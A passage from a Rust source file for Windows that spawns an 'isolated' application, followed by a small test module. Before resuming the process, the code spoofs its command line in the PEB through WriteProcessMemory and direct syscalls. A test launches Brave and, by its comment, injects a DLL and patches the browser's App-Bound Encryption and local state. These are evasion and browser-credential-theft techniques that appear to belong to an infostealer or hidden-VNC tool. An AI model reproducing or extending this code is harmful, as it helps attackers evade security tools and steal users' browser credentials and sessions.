                                        let _ = WriteProcessMemory(
                                            pi.hProcess,
                                            p_cmdline as *mut _,
                                            &params.command_line as *const _ as *const _,
                                            std::mem::size_of::<syscalls::UNICODE_STRING>(),
                                            Some(&mut bytes_written)
                                        );
                                        crate::debug_log::log_debug("spawn_isolated_app: PEB spoofed command line successfully with SOTA memory allocation (Direct Syscall)");
                                    }
                                }
                             }
                         }
                     }
                     let _ = windows::Win32::System::Memory::VirtualFree(stub, 0, windows::Win32::System::Memory::MEM_RELEASE);
                 }
             }
             
             if let Some(job) = job_guard.handle {
                 crate::debug_log::log_debug(&format!("spawn_isolated_app: Assigning process {} to job...", pi.dwProcessId));
                 let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
             }
             crate::debug_log::log_debug(&format!("spawn_isolated_app: Resuming thread {}...", pi.dwThreadId));
             let _ = windows::Win32::System::Threading::ResumeThread(pi.hThread);
             let _ = CloseHandle(pi.hThread);
             let _ = CloseHandle(pi.hProcess);
         }
     } else {
         unsafe {
             if let Some(job) = job_guard.handle {
                 crate::debug_log::log_debug(&format!("spawn_isolated_app: Assigning virtual desktop process {} to job...", pi.dwProcessId));
                 let _ = windows::Win32::System::JobObjects::AssignProcessToJobObject(job, pi.hProcess);
             }
             let _ = CloseHandle(pi.hThread);
             let _ = CloseHandle(pi.hProcess);
         }
     }

     crate::debug_log::log_debug(&format!("spawn_isolated_app: Finished. dwProcessId={}, avnc_profile_dir={:?}", pi.dwProcessId, avnc_profile_dir));
     Ok((pi.dwProcessId, avnc_profile_dir))
}

#[cfg(windows)]
#[cfg(test)]
mod tests {
    use super::paths::parse_command_line;

    #[test]
    fn test_parse_command_line() {
        let (prog, args) = parse_command_line(r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --arg1 "some value" --arg2"#);
        assert_eq!(prog, r#"C:\Program Files\Google\Chrome\Application\chrome.exe"#);
        assert_eq!(args, vec!["--arg1".to_string(), "some value".to_string(), "--arg2".to_string()]);

        let (prog, args) = parse_command_line(r#"notepad.exe "hello world.txt""#);
        assert_eq!(prog, "notepad.exe");
        assert_eq!(args, vec!["hello world.txt".to_string()]);

        let (prog, args) = parse_command_line(r#"C:\MySpace\app.exe --my-arg="some spaced arg""#);
        assert_eq!(prog, r#"C:\MySpace\app.exe"#);
        assert_eq!(args, vec![r#"--my-arg=some spaced arg"#.to_string()]);
    }
    
    #[test]
    fn test_spawn_isolated_app_chrome_abe() {
        let mut job_guard = super::JobGuard { handle: None, terminate_on_drop: true };
        unsafe {
            if let Ok(job) = windows::Win32::System::JobObjects::CreateJobObjectW(None, None) {
                job_guard.handle = Some(job);
            }
        }
        
        // This will launch Brave, trigger the ABE patching, wait for the DLL to be injected, patch the local state, and write to our debug log
        let res = super::spawn_isolated_app("brave.exe", &mut job_guard, None);
        
        // We just let it run for a bit to ensure injection completes, then JobGuard drops and kills it
        std::thread::sleep(std::time::Duration::from_secs(3));
        
        assert!(res.is_ok(), "Failed to spawn isolated app: {:?}", res);
    }
}
